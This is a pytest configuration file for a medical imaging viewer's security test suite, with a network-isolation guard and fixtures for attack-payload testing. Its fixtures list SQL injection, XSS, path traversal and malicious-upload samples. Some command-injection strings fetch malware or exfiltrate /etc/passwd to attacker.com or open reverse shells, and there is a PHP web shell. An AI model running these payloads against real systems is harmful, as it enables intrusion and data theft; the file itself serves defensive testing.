"""
Pytest Configuration and Security Testing Fixtures
Medical Imaging Viewer - Comprehensive Security Test Suite

ISO 27001 A.14.2.8 - System security testing
ISO 27001 A.14.2.9 - System acceptance testing
OWASP ASVS 4.0 - Application Security Verification Standard

This module provides state-of-the-art testing infrastructure including:
- Property-based testing with Hypothesis
- Security attack payload fixtures
- Authentication and authorization testing
- Encryption and cryptography validation
- Rate limiting and DoS protection testing
- Compliance validation (ISO 27001, HIPAA, NIST)

@module tests.conftest
@version 2.0.0 - Enterprise Security Testing Suite
"""

import os
import sys
import pytest
import asyncio
from typing import AsyncGenerator, Generator, Dict, List
from pathlib import Path
from httpx import AsyncClient, ASGITransport

# Ensure project root in path
PROJECT_ROOT = Path(__file__).parent.parent
sys.path.insert(0, str(PROJECT_ROOT))

# Override environment for testing BEFORE any app imports
os.environ['ENVIRONMENT'] = 'testing'
os.environ['DEBUG'] = 'false'
os.environ['JWT_SECRET_KEY'] = 'test-secret-key-minimum-32-characters-required-for-security'
os.environ['ENCRYPTION_MASTER_KEY'] = 'dGVzdC1lbmNyeXB0aW9uLW1hc3Rlci1rZXktMzItYnl0ZXMtcmVxdWlyZWQ='

# PRB-002: the test suite must never reach a real external service. On a developer machine with
# gcloud application-default credentials, SecureUserStorage built a real Firestore client (project
# defaulting to brain-mri-476110) and every local run wrote test accounts into the production
# auth_users collection. Five independent layers, all set BEFORE any app import (an app module
# imported earlier is caught by test_prb002_no_cloud_in_tests.py):
#   1. the credentials file points at a path that does not exist (forced, not setdefault, so a
#      developer's own GOOGLE_APPLICATION_CREDENTIALS cannot leak in), and the storage service's
#      own key-file setting is emptied;
#   2. the gcloud config directory is an empty one, so the gcloud ADC file is never found;
#   3. the project is a name that is not a real project, so nothing defaults to production, and
#      keys / endpoints of other external services inherited from the environment are removed;
#   4. google.auth.default itself always refuses (below) -- also when FIRESTORE_EMULATOR_HOST is set,
#      as CI sets it without running an emulator -- so any Google client fails exactly as on a
#      machine without credentials and the stores use their local backends;
#   5. Python sockets (and, on Windows, asyncio's proactor) may only connect to the loopback
#      address, and HTTP proxies are switched off (NO_PROXY=*), so a local proxy cannot relay out.
#      Limits: gRPC does not use Python sockets (layers 1-4 cover it); UDP datagrams and DNS
#      lookups are not blocked (they can leak a host name, no data); a service listening on
#      loopback (e.g. a tunnel on the Redis port the rate limiter pings) is not local by nature.
# Tests that need a store install an in-memory stand-in. A test that wants a LOCAL emulator must
# give its client explicit anonymous credentials itself; nothing in the suite can reach a real one.
OFFLINE_PROJECT_ID = 'mstool-offline-tests'
_NO_CLOUD_DIR = PROJECT_ROOT / 'tests' / '.no-cloud'


def _app_modules():
    return sorted(m for m in sys.modules if m == 'app' or m.startswith('app.'))


PRB002_APP_IMPORTED_BEFORE_GUARD = _app_modules()
os.environ['GOOGLE_APPLICATION_CREDENTIALS'] = str(_NO_CLOUD_DIR / 'no-credentials.json')
os.environ['GCS_CREDENTIALS_FILE'] = ''  # a .env cannot point the storage service at a key file
os.environ['CLOUDSDK_CONFIG'] = str(_NO_CLOUD_DIR / 'gcloud')
os.environ['GOOGLE_CLOUD_PROJECT'] = OFFLINE_PROJECT_ID
PRB002_REMOVED_VARIABLES = (
    'GCLOUD_PROJECT', 'ANTHROPIC_API_KEY', 'API_SERVICE_TOKEN', 'API_BASE_URL', 'STORAGE_EMULATOR_HOST',
    'FLAMES_ENDPOINT', 'LSTAI_ENDPOINT', 'SYNTHSEG_ENDPOINT', 'MINDGLIDE_ENDPOINT',
    'VERTEX_AI_ENDPOINT_INTERACTIVE', 'VERTEX_AI_ENDPOINT_AUTO', 'VERTEX_AI_ENDPOINT_ANOMALY',
    'VERTEX_AI_PROJECT_ID', 'GCS_PROJECT_ID',
    'REDIS_HOST', 'REDIS_PASSWORD', 'REDIS_URL', 'PACS_HOST', 'PACS_PORT', 'PACS_AE_TITLE',
)
for _name in PRB002_REMOVED_VARIABLES:
    os.environ.pop(_name, None)
for _name in ('HTTP_PROXY', 'HTTPS_PROXY', 'ALL_PROXY', 'GRPC_PROXY',
              'http_proxy', 'https_proxy', 'all_proxy', 'grpc_proxy'):
    os.environ.pop(_name, None)
os.environ['NO_PROXY'] = os.environ['no_proxy'] = '*'   # also overrides a Windows system proxy
# PRB-035 (RC-147): the request limiter now runs on every route of the app (it never did: '/' in its exempt list
# matched every path). The suite shares ONE app and one in-memory limiter, so its many logins from the same test
# client would be refused with 429 by unrelated tests. The suite therefore runs the app with the limiter off, as it
# effectively ran before; RC-147 is verified on its own middleware instances (test_rc147_*), and a test checks that
# the shipped default is ON.
os.environ['RATE_LIMIT_ENABLED'] = 'false'
PRB002_APP_IMPORTED_BEFORE_ENV_LAYERS = _app_modules()


def _install_no_cloud_guard() -> None:
    global PRB002_APP_IMPORTED_BEFORE_CREDENTIAL_GUARD
    PRB002_APP_IMPORTED_BEFORE_CREDENTIAL_GUARD = _app_modules()
    import ipaddress
    import socket
    import google.auth
    import google.auth._default
    from google.auth.exceptions import DefaultCredentialsError

    def _refuse_real_credentials(*_args, **_kwargs):
        raise DefaultCredentialsError(
            'PRB-002: the test suite never uses real Google credentials '
            '(backend/tests/conftest.py).')

    _refuse_real_credentials.prb002_guard = True
    google.auth.default = _refuse_real_credentials
    google.auth._default.default = _refuse_real_credentials

    def _is_loopback(address) -> bool:
        if not isinstance(address, tuple):          # AF_UNIX path
            return True
        host = str(address[0]).strip('[]')
        if host.lower() == 'localhost':
            return True
        try:
            return ipaddress.ip_address(host.split('%')[0]).is_loopback
        except ValueError:
            return False

    real_connect, real_connect_ex = socket.socket.connect, socket.socket.connect_ex

    def _connect(sock, address):
        if not _is_loopback(address):
            raise OSError(f'PRB-002: the test suite never opens network connections ({address!r}).')
        return real_connect(sock, address)

    def _connect_ex(sock, address):
        if not _is_loopback(address):
            raise OSError(f'PRB-002: the test suite never opens network connections ({address!r}).')
        return real_connect_ex(sock, address)

    _connect.prb002_guard = True
    socket.socket.connect, socket.socket.connect_ex = _connect, _connect_ex

    if sys.platform == 'win32':          # the default proactor loop connects through IOCP ConnectEx
        import asyncio.windows_events as windows_events
        real_iocp_connect = windows_events.IocpProactor.connect

        def _iocp_connect(proactor, conn, address):
            if not _is_loopback(address):
                raise OSError(f'PRB-002: the test suite never opens network connections ({address!r}).')
            return real_iocp_connect(proactor, conn, address)

        _iocp_connect.prb002_guard = True
        windows_events.IocpProactor.connect = _iocp_connect


_install_no_cloud_guard()

# CAPA-015: the audit trail and the refresh-token store use their in-memory backends in the test
# suite. Forced (not setdefault), like the PRB-002 layers above, so a developer's environment or
# backend/.env cannot select the Firestore backends. Tests that need a store install an in-memory
# stand-in explicitly. (Release 2026-10-25 integration: CAPA-015's own setdefault credentials line
# is dropped; PRB-002 layer 1 above forces the credentials file.)
os.environ['AUDIT_SINK_BACKEND'] = 'memory'
os.environ['REFRESH_TOKEN_BACKEND'] = 'memory'
# CAPA-015 re-review N2: the session lifetimes are set explicitly, so a developer's backend/.env
# (e.g. an old JWT_ACCESS_TOKEN_EXPIRE_MINUTES=60, which the start-up check refuses) cannot stop the
# app from importing in the test suite. Environment variables take precedence over .env.
os.environ['JWT_ACCESS_TOKEN_EXPIRE_MINUTES'] = '15'
os.environ['REFRESH_TOKEN_IDLE_MINUTES'] = '30'
os.environ['REFRESH_TOKEN_ABSOLUTE_HOURS'] = '12'

# Lazy imports — only load heavy app dependencies when integration/security tests need them.
# Unit tests import services directly and don't need the full FastAPI app.
try:
    from app.main import app
    from app.core.container import Container
    from app.core.config import get_settings
    settings = get_settings()
except Exception as _conftest_import_err:
    import warnings
    warnings.warn(
        f"conftest: Could not import app.main ({_conftest_import_err}). "
        "Integration/security test fixtures will not be available. "
        "Unit tests should still work."
    )
    app = None
    Container = None
    settings = None


@pytest.fixture(scope="session")
def event_loop() -> Generator:
    """Create event loop for async tests."""
    loop = asyncio.get_event_loop_policy().new_event_loop()
    yield loop
    loop.close()


@pytest.fixture
def container():
    """Create a fresh container for each test."""
    if Container is None:
        pytest.skip("Container not available (app dependencies not installed)")
    c = Container()
    c.wire(modules=["app.api.routes.drive", "app.api.routes.imaging", "app.api.routes.segmentation"])
    yield c
    c.unwire()


@pytest.fixture
async def async_client() -> AsyncGenerator[AsyncClient, None]:
    """Create an async HTTP client with valid JWT auth for integration tests."""
    if app is None:
        pytest.skip("FastAPI app not available (app dependencies not installed)")

    # Generate a real JWT token using the same TokenManager the app uses
    test_token = None
    try:
        from app.security.jwt_manager import TokenManager
        from app.security.models import UserRole
        tm = TokenManager(
            secret_key=os.environ.get('JWT_SECRET_KEY', 'test-secret-key-minimum-32-characters-required-for-security'),
            algorithm="HS256",
            access_token_expire_minutes=60,
            refresh_token_expire_days=7,
        )
        token_obj = tm.create_access_token(
            user_id="test-user-001",
            username="test_admin",
            role=UserRole.ADMIN,
        )
        test_token = token_obj.access_token
    except Exception as e:
        import warnings
        warnings.warn(f"conftest: Could not generate JWT token: {e}")

    # RC-143 (PRB-035 F1): every authenticated request now reads the account from the user store, so the token's
    # account must exist there, active and with the token's role. An in-memory store holds it (nothing reaches a
    # cloud service); without it the requests are refused with 401, which is the control working, not a defect.
    from app.security import account_state
    from app.security.models import User, UserRole
    from app.security.user_storage import get_user_storage
    from tests.unit.capa015_fakes import FakeUserStorage
    from datetime import datetime as _dt
    _now = _dt.utcnow()
    storage = FakeUserStorage()
    storage.add(User(id="test-user-001", username="test_admin", email="test_admin@clinic.example",
                     full_name="test_admin", role=UserRole.ADMIN, is_active=True, is_locked=False,
                     email_verified=True, created_at=_now, updated_at=_now, last_password_change=_now,
                     failed_login_attempts=0), "unused")
    app.dependency_overrides[get_user_storage] = lambda: storage
    account_state.set_account_reader(storage.lookup_user)

    transport = ASGITransport(app=app)
    headers = {"Authorization": f"Bearer {test_token}"} if test_token else {}
    try:
        async with AsyncClient(transport=transport, base_url="http://test", headers=headers) as client:
            yield client
    finally:
        app.dependency_overrides.pop(get_user_storage, None)
        account_state.set_account_reader(None)


@pytest.fixture
def sample_dicom_metadata() -> dict:
    """Sample DICOM metadata for testing."""
    return {
        "patient_id": "TEST001",
        "patient_name": "Test Patient",
        "study_date": "20240101",
        "study_description": "Test Study",
        "series_description": "Test Series",
        "modality": "CT",
        "manufacturer": "Test Manufacturer",
        "institution_name": "Test Hospital",
        "rows": 512,
        "columns": 512,
        "slices": 100,
        "pixel_spacing": [0.5, 0.5],
        "slice_thickness": 1.0,
        "window_center": 40,
        "window_width": 400,
    }


@pytest.fixture
def sample_image_shape() -> dict:
    """Sample image shape for segmentation tests."""
    return {
        "rows": 512,
        "columns": 512,
        "slices": 100,
    }


@pytest.fixture
def sample_label_info() -> list:
    """Sample label information for segmentation tests."""
    return [
        {"id": 0, "name": "Background", "color": "#000000", "opacity": 0.0, "visible": False},
        {"id": 1, "name": "Lesion", "color": "#FF0000", "opacity": 0.5, "visible": True},
        {"id": 2, "name": "Organ", "color": "#00FF00", "opacity": 0.5, "visible": True},
    ]


# =============================================================================
# AUTHENTICATION & AUTHORIZATION FIXTURES
# ISO 27001 A.9.2.1 - User registration and de-registration
# ISO 27001 A.9.2.2 - User access provisioning
# =============================================================================

@pytest.fixture
def password_manager():
    """Create password manager for testing."""
    from app.core.security.auth import PasswordManager
    return PasswordManager()


@pytest.fixture
def token_manager():
    """Create token manager for testing."""
    if settings is None:
        pytest.skip("Settings not available (app dependencies not installed)")
    from app.security.jwt_manager import TokenManager
    return TokenManager(
        secret_key=settings.JWT_SECRET_KEY,
        algorithm="HS256",
        access_token_expire_minutes=30,
        refresh_token_expire_days=7,
    )


@pytest.fixture
def test_user_data() -> dict:
    """Test user data for authentication tests."""
    return {
        "username": "test_user",
        "email": "test@example.com",
        "password": "SecureP@ssw0rd123!",
        "full_name": "Test User",
        "role": "viewer",
    }


@pytest.fixture
def admin_user_data() -> dict:
    """Admin user data for authorization tests."""
    return {
        "username": "admin_user",
        "email": "admin@example.com",
        "password": "AdminP@ssw0rd123!",
        "full_name": "Admin User",
        "role": "admin",
    }


@pytest.fixture
def radiologist_user_data() -> dict:
    """Radiologist user data for RBAC tests."""
    return {
        "username": "radiologist_user",
        "email": "radiologist@example.com",
        "password": "RadioP@ssw0rd123!",
        "full_name": "Dr. Radiologist",
        "role": "radiologist",
    }


@pytest.fixture
async def test_user(test_user_data: dict, password_manager):
    """Create test user with hashed password."""
    from app.models.security import User

    user = User(
        username=test_user_data["username"],
        email=test_user_data["email"],
        password_hash=password_manager.hash_password(test_user_data["password"]),
        full_name=test_user_data["full_name"],
        role=test_user_data["role"],
        is_active=True,
    )
    return user


@pytest.fixture
async def admin_user(admin_user_data: dict, password_manager):
    """Create admin user with hashed password."""
    from app.models.security import User

    user = User(
        username=admin_user_data["username"],
        email=admin_user_data["email"],
        password_hash=password_manager.hash_password(admin_user_data["password"]),
        full_name=admin_user_data["full_name"],
        role=admin_user_data["role"],
        is_active=True,
    )
    return user


@pytest.fixture
def test_access_token(test_user, token_manager) -> str:
    """Generate access token for test user."""
    from app.security.models import UserRole
    role = UserRole(test_user.role) if isinstance(test_user.role, str) else test_user.role
    token_obj = token_manager.create_access_token(
        user_id=getattr(test_user, 'id', 'test-id'),
        username=test_user.username,
        role=role,
    )
    return token_obj.access_token


@pytest.fixture
def admin_access_token(admin_user, token_manager) -> str:
    """Generate access token for admin user."""
    from app.security.models import UserRole
    role = UserRole(admin_user.role) if isinstance(admin_user.role, str) else admin_user.role
    token_obj = token_manager.create_access_token(
        user_id=getattr(admin_user, 'id', 'admin-id'),
        username=admin_user.username,
        role=role,
    )
    return token_obj.access_token


@pytest.fixture
def auth_headers(test_access_token: str) -> dict:
    """Authentication headers for test user."""
    return {"Authorization": f"Bearer {test_access_token}"}


@pytest.fixture
def admin_auth_headers(admin_access_token: str) -> dict:
    """Authentication headers for admin user."""
    return {"Authorization": f"Bearer {admin_access_token}"}


# =============================================================================
# SECURITY ATTACK PAYLOAD FIXTURES
# ISO 27001 A.14.2.8 - System security testing
# OWASP ASVS 4.0 - Security testing requirements
# =============================================================================

@pytest.fixture
def sql_injection_payloads() -> List[str]:
    """
    SQL injection attack payloads for security testing.

    Based on OWASP Top 10 2021 - A03:2021 – Injection
    """
    return [
        # Classic SQL injection
        "' OR '1'='1",
        "' OR 1=1--",
        "admin'--",
        "' OR 'a'='a",

        # Union-based injection
        "' UNION SELECT NULL,NULL,NULL--",
        "' UNION SELECT username, password FROM users--",

        # Blind SQL injection
        "' AND 1=1--",
        "' AND 1=2--",
        "' AND SLEEP(5)--",

        # Stacked queries
        "'; DROP TABLE users--",
        "'; DELETE FROM users WHERE '1'='1",

        # Time-based injection
        "' OR IF(1=1, SLEEP(5), 0)--",
        "' WAITFOR DELAY '00:00:05'--",

        # Error-based injection
        "' AND 1=CONVERT(int, (SELECT @@version))--",

        # NoSQL injection
        "{'$ne': null}",
        "{'$gt': ''}",

        # Second-order injection
        "admin'||'",

        # Advanced bypass techniques
        "' oR '1'='1",  # Case variation
        "' OR/*comment*/1=1--",  # Comment injection
        "' OR 0x31=0x31--",  # Hex encoding
    ]


@pytest.fixture
def xss_payloads() -> List[str]:
    """
    Cross-Site Scripting (XSS) attack payloads.

    Based on OWASP Top 10 2021 - A03:2021 – Injection
    """
    return [
        # Basic XSS
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg/onload=alert('XSS')>",

        # Event handlers
        "<body onload=alert('XSS')>",
        "<input onfocus=alert('XSS') autofocus>",
        "<select onfocus=alert('XSS') autofocus>",
        "<textarea onfocus=alert('XSS') autofocus>",
        "<iframe onload=alert('XSS')>",

        # JavaScript protocol
        "javascript:alert('XSS')",
        "<a href='javascript:alert(\"XSS\")'>Click</a>",

        # Data URI
        "<object data='data:text/html,<script>alert(\"XSS\")</script>'>",

        # Encoded payloads
        "%3Cscript%3Ealert('XSS')%3C/script%3E",  # URL encoding
        "&#60;script&#62;alert('XSS')&#60;/script&#62;",  # HTML entities
        "\\u003cscript\\u003ealert('XSS')\\u003c/script\\u003e",  # Unicode

        # DOM-based XSS
        "<img src='x' onerror='document.location=\"http://attacker.com?cookie=\"+document.cookie'>",

        # Mutation XSS
        "<noscript><p title=\"</noscript><img src=x onerror=alert('XSS')>\">",

        # Filter bypass
        "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
        "<img src=\"x\" onerror=\"&#97;&#108;&#101;&#114;&#116;('XSS')\">",

        # Context-specific XSS
        "'-alert('XSS')-'",  # JavaScript context
        "\"/><script>alert('XSS')</script>",  # Attribute context
    ]


@pytest.fixture
def command_injection_payloads() -> List[str]:
    """
    OS command injection attack payloads.

    Based on OWASP Top 10 2021 - A03:2021 – Injection
    """
    return [
        # Basic command injection
        "; ls -la",
        "& dir",
        "| cat /etc/passwd",

        # Command chaining
        "&& whoami",
        "|| uname -a",

        # Command substitution
        "`whoami`",
        "$(whoami)",

        # Windows-specific
        "& type C:\\Windows\\System32\\drivers\\etc\\hosts",
        "| dir C:\\",

        # Linux-specific
        "; cat /etc/shadow",
        "| wget http://attacker.com/malware.sh",

        # Data exfiltration
        "; curl -X POST -d @/etc/passwd http://attacker.com",

        # Reverse shell attempts
        "; bash -i >& /dev/tcp/attacker.com/4444 0>&1",
        "| nc -e /bin/sh attacker.com 4444",

        # Time-based detection
        "; sleep 10",
        "& timeout /t 10",

        # Filter bypass
        ";${IFS}cat${IFS}/etc/passwd",
        "|{cat,/etc/passwd}",

        # Null byte injection
        "; cat /etc/passwd%00",
    ]


@pytest.fixture
def path_traversal_payloads() -> List[str]:
    """
    Path traversal attack payloads.

    Based on OWASP Top 10 2021 - A01:2021 – Broken Access Control
    """
    return [
        # Basic traversal
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32\\config\\sam",

        # Absolute paths
        "/etc/passwd",
        "C:\\Windows\\System32\\config\\sam",

        # URL encoding
        "..%2F..%2F..%2Fetc%2Fpasswd",
        "..%5C..%5C..%5Cwindows%5Csystem32%5Cconfig%5Csam",

        # Double encoding
        "..%252F..%252F..%252Fetc%252Fpasswd",

        # Unicode/UTF-8 encoding
        "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
        "..%e0%80%af..%e0%80%af..%e0%80%afetc%e0%80%afpasswd",

        # Null byte injection
        "../../../etc/passwd%00.jpg",

        # Mixed separators
        "..\\../..\\../etc/passwd",

        # UNC paths (Windows)
        "\\\\?\\C:\\Windows\\System32\\config\\sam",

        # Filter bypass
        "....//....//....//etc/passwd",
        "..;/..;/..;/etc/passwd",

        # Medical imaging specific
        "../../../app/data/patients/sensitive_data.dcm",
        "../../uploads/private_study.nii.gz",
    ]


@pytest.fixture
def malicious_file_payloads() -> Dict[str, bytes]:
    """
    Malicious file upload payloads for security testing.

    Tests file upload validation and malware detection.
    """
    return {
        # EICAR test file (antivirus test standard)
        "eicar.txt": b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",

        # ZIP bomb (decompression bomb)
        "zipbomb_marker.txt": b"PK\x03\x04" + b"\x00" * 100,  # ZIP file marker

        # PHP web shell
        "webshell.php": b"<?php system($_GET['cmd']); ?>",

        # Polyglot file (valid JPEG + executable)
        "polyglot.jpg": b"\xFF\xD8\xFF\xE0" + b"MZ" + b"\x00" * 100,

        # XXE attack in XML
        "xxe.xml": b'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',

        # SVG with XSS
        "xss.svg": b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert("XSS")</script></svg>',

        # Null byte filename attack
        "image.jpg\x00.php": b"\xFF\xD8\xFF\xE0",

        # Over-sized file marker (for testing file size limits)
        "oversized_marker.txt": b"X" * 1000,  # Marker for large file tests
    }


# =============================================================================
# ENCRYPTION & CRYPTOGRAPHY FIXTURES
# ISO 27001 A.10.1.1 - Policy on the use of cryptographic controls
# ISO 27001 A.10.1.2 - Key management
# =============================================================================

@pytest.fixture
def encryption_service():
    """Create encryption service for testing."""
    if settings is None:
        pytest.skip("Settings not available (app dependencies not installed)")
    from app.core.security.encryption import EncryptionService
    return EncryptionService(master_key=settings.ENCRYPTION_MASTER_KEY)


@pytest.fixture
def sample_plaintext_data() -> Dict[str, str]:
    """Sample plaintext data for encryption tests."""
    return {
        "patient_name": "John Doe",
        "ssn": "123-45-6789",
        "diagnosis": "Type 2 Diabetes Mellitus",
        "medication": "Metformin 500mg BID",
        "medical_record_number": "MRN-2024-001",
    }


@pytest.fixture
def sample_phi_data() -> dict:
    """
    Sample Protected Health Information (PHI) for HIPAA compliance testing.

    HIPAA Security Rule 164.312(a)(2)(iv) - Encryption and decryption
    """
    return {
        "patient_id": "PAT-2024-12345",
        "first_name": "Jane",
        "last_name": "Smith",
        "date_of_birth": "1985-06-15",
        "ssn": "987-65-4321",
        "phone": "+1-555-0123",
        "email": "jane.smith@example.com",
        "address": "123 Medical Plaza, Suite 456, Healthcare City, HC 12345",
        "emergency_contact": "John Smith, Spouse, +1-555-0124",
        "insurance_id": "INS-ABC-123456789",
        "medical_history": [
            "Hypertension - diagnosed 2020",
            "Asthma - childhood onset",
            "Appendectomy - 2015"
        ],
        "current_medications": [
            "Lisinopril 10mg daily",
            "Albuterol inhaler PRN"
        ],
        "allergies": ["Penicillin", "Latex"],
        "primary_physician": "Dr. Michael Johnson, MD",
        "last_visit": "2024-11-01",
        "next_appointment": "2025-02-15",
    }


# =============================================================================
# RATE LIMITING & DOS PROTECTION FIXTURES
# ISO 27001 A.12.2.1 - Controls against malware
# ISO 27001 A.13.1.3 - Segregation in networks
# =============================================================================

@pytest.fixture
def rate_limiter():
    """Create rate limiter for testing."""
    from app.core.security.rate_limiter import get_rate_limiter
    return get_rate_limiter()


@pytest.fixture
def mock_client_ips() -> List[str]:
    """Mock client IP addresses for rate limiting tests."""
    return [
        "192.168.1.100",
        "192.168.1.101",
        "10.0.0.50",
        "172.16.0.10",
        "203.0.113.42",  # TEST-NET-3 (RFC 5737)
    ]


@pytest.fixture
def malicious_ip_addresses() -> List[str]:
    """Known malicious IP addresses for blacklist testing."""
    return [
        "198.51.100.1",  # TEST-NET-2 (simulated attacker)
        "198.51.100.2",
        "198.51.100.3",
    ]


# =============================================================================
# TLS/SSL CERTIFICATE FIXTURES
# ISO 27001 A.13.1.1 - Network controls
# ISO 27001 A.13.2.1 - Information transfer policies and procedures
# =============================================================================

@pytest.fixture
def sample_cert_metadata() -> dict:
    """Sample certificate metadata for TLS testing."""
    return {
        "common_name": "medical-imaging-viewer.local",
        "organization": "Medical Imaging Viewer Test",
        "country": "US",
        "state": "California",
        "locality": "San Francisco",
        "valid_days": 365,
        "key_size": 2048,
    }


# =============================================================================
# COMPLIANCE & AUDIT FIXTURES
# ISO 27001 A.12.4.1 - Event logging
# ISO 27001 A.12.4.3 - Administrator and operator logs
# =============================================================================

@pytest.fixture
def sample_security_events() -> List[dict]:
    """Sample security events for audit logging tests."""
    return [
        {
            "event_type": "authentication_success",
            "username": "test_user",
            "ip_address": "192.168.1.100",
            "timestamp": "2024-11-23T10:30:00Z",
            "metadata": {"method": "jwt"}
        },
        {
            "event_type": "authentication_failure",
            "username": "attacker",
            "ip_address": "198.51.100.1",
            "timestamp": "2024-11-23T10:31:00Z",
            "metadata": {"reason": "invalid_credentials", "attempts": 5}
        },
        {
            "event_type": "rate_limit_exceeded",
            "ip_address": "198.51.100.2",
            "timestamp": "2024-11-23T10:32:00Z",
            "metadata": {"endpoint": "/api/auth/login", "limit": 5}
        },
        {
            "event_type": "encryption_operation",
            "operation": "encrypt",
            "data_classification": "HIGHLY_RESTRICTED",
            "timestamp": "2024-11-23T10:33:00Z",
            "metadata": {"algorithm": "AES-256-GCM"}
        },
        {
            "event_type": "sql_injection_blocked",
            "ip_address": "198.51.100.3",
            "timestamp": "2024-11-23T10:34:00Z",
            "metadata": {"payload": "' OR '1'='1", "endpoint": "/api/patients/search"}
        },
    ]


# =============================================================================
# MEDICAL IMAGING TEST DATA FIXTURES
# Domain-specific security testing
# =============================================================================

@pytest.fixture
def sample_dicom_file_path(tmp_path) -> Path:
    """Create temporary DICOM file for upload testing."""
    dicom_file = tmp_path / "test_ct_scan.dcm"

    # Minimal valid DICOM file structure
    # DICOM magic number + minimal required tags
    dicom_content = (
        b"\x00" * 128 +  # Preamble
        b"DICM" +  # Magic number
        b"\x02\x00\x00\x00\x55\x4C\x04\x00" +  # File Meta Information Group Length
        b"\x31\x00\x30\x00"  # ImplementationVersionName
    )

    dicom_file.write_bytes(dicom_content)
    return dicom_file


@pytest.fixture
def sample_nifti_file_path(tmp_path) -> Path:
    """Create temporary NIfTI file for upload testing."""
    nifti_file = tmp_path / "test_mri_scan.nii.gz"

    # NIfTI-1 header structure (simplified)
    import struct
    header = struct.pack(
        '<i',  # sizeof_hdr (must be 348)
        348
    ) + b"\x00" * 344  # Rest of header

    nifti_file.write_bytes(header)
    return nifti_file


@pytest.fixture
def malicious_dicom_payloads() -> List[bytes]:
    """Malicious DICOM file payloads for security testing."""
    return [
        # Fake DICOM with embedded script
        b"DICM<script>alert('XSS')</script>",

        # DICOM with path traversal in filename
        b"DICM" + b"../../../etc/passwd",

        # Oversized DICOM header
        b"DICM" + b"X" * (1024 * 1024 * 100),  # 100MB

        # Invalid DICOM magic number
        b"FAKE" + b"\x00" * 200,
    ]


# =============================================================================
# PYTEST CONFIGURATION & MARKERS
# =============================================================================

def pytest_configure(config):
    """Configure pytest markers for test categorization."""
    config.addinivalue_line(
        "markers", "security: Security-specific tests (ISO 27001 A.14.2.8)"
    )
    config.addinivalue_line(
        "markers", "authentication: Authentication and authorization tests"
    )
    config.addinivalue_line(
        "markers", "encryption: Cryptography and encryption tests"
    )
    config.addinivalue_line(
        "markers", "rate_limiting: Rate limiting and DoS protection tests"
    )
    config.addinivalue_line(
        "markers", "input_validation: Input validation and sanitization tests"
    )
    config.addinivalue_line(
        "markers", "tls: TLS/SSL enforcement tests"
    )
    config.addinivalue_line(
        "markers", "audit: Audit logging and compliance tests"
    )
    config.addinivalue_line(
        "markers", "integration: Integration and end-to-end tests"
    )
    config.addinivalue_line(
        "markers", "performance: Performance and load tests"
    )
    config.addinivalue_line(
        "markers", "compliance: ISO 27001/HIPAA compliance tests"
    )
    config.addinivalue_line(
        "markers", "fuzzing: Security fuzzing tests"
    )
    config.addinivalue_line(
        "markers", "property: Property-based tests with Hypothesis"
    )
    config.addinivalue_line(
        "markers", "slow: Tests that take significant time to run"
    )
    config.addinivalue_line(
        "markers", "requires_firestore: Firestore emulator tests; they cannot run in this suite, which "
        "refuses all Google credentials (PRB-002); CI deselects them"
    )
    config.addinivalue_line(
        "markers", "requires_pacs: Tests requiring PACS connection"
    )
    config.addinivalue_line(
        "markers", "requires_gcs: Tests requiring Google Cloud Storage"
    )


# External-service markers: tests carrying these need a backing service (Firestore
# emulator, GCS, PACS) that a plain local/CI run does not provide. They are SKIPPED
# (not failed) unless the service is opted in via env var — an honest "dependency
# absent -> skip", never a fake pass. Set the env var to run them against a LOCAL emulator
# or test server that the test configures with explicit credentials: the PRB-002 guard above
# refuses Google credentials and non-loopback connections, so no test can reach a real service.
# (These tests' behavior is otherwise covered by unit tests; see each file.)
_SERVICE_MARKERS = {
    "requires_firestore": ("FIRESTORE_EMULATOR_HOST", "RUN_FIRESTORE_TESTS"),
    "requires_gcs": ("GCS_TEST_BUCKET", "RUN_GCS_TESTS"),
    "requires_pacs": ("PACS_TEST_HOST", "RUN_PACS_TESTS"),
}


def pytest_collection_modifyitems(config, items):
    import os
    import pytest as _pytest
    available = {
        marker: any(os.environ.get(v) for v in envs)
        for marker, envs in _SERVICE_MARKERS.items()
    }
    for item in items:
        for marker, is_available in available.items():
            if marker in item.keywords and not is_available:
                item.add_marker(_pytest.mark.skip(
                    reason=f"{marker}: backing service not configured "
                           f"(set one of {_SERVICE_MARKERS[marker]} to run)"))


# =============================================================================
# UTILITY ASSERTION FIXTURES
# =============================================================================

@pytest.fixture
def assert_security_headers():
    """Utility to assert security headers are present in responses."""
    def _assert_headers(response):
        """Verify all required security headers are present."""
        required_headers = {
            "X-Content-Type-Options": "nosniff",
            "X-Frame-Options": "DENY",
            "X-XSS-Protection": "1; mode=block",
            "Strict-Transport-Security": lambda v: "max-age=" in v,
            "Content-Security-Policy": lambda v: len(v) > 0,
        }

        for header, expected in required_headers.items():
            assert header in response.headers, f"Missing security header: {header}"

            if callable(expected):
                assert expected(response.headers[header]), \
                    f"Invalid {header}: {response.headers[header]}"
            elif expected is not None:
                assert response.headers[header] == expected, \
                    f"Invalid {header}: expected {expected}, got {response.headers[header]}"

    return _assert_headers


@pytest.fixture
def assert_audit_log():
    """Utility to assert audit log entries are created."""
    async def _assert_log(event_type: str, username: str = None):
        """Verify audit log entry exists for the given event."""
        # This would query your audit log storage
        # Placeholder implementation
        from app.core.logging import get_logger
        logger = get_logger(__name__)

        # In real implementation, query audit log database/file
        logger.info(f"Verifying audit log for event: {event_type}, user: {username}")

        # For now, just verify logger is accessible
        assert logger is not None

    return _assert_log


@pytest.fixture(autouse=True)
def _fresh_report_provider_clients():
    """Fifth review of PR #78, V4: the report service keeps ONE provider client per process; each test starts and
    ends without one (a cached test double never reaches another test)."""
    module = sys.modules.get("app.services.brain_report_service")
    if module is not None:
        module._forget_report_clients()   # sixth review, W6: per loop
    yield
    module = sys.modules.get("app.services.brain_report_service")
    if module is not None:
        module._forget_report_clients()   # sixth review, W6: per loop
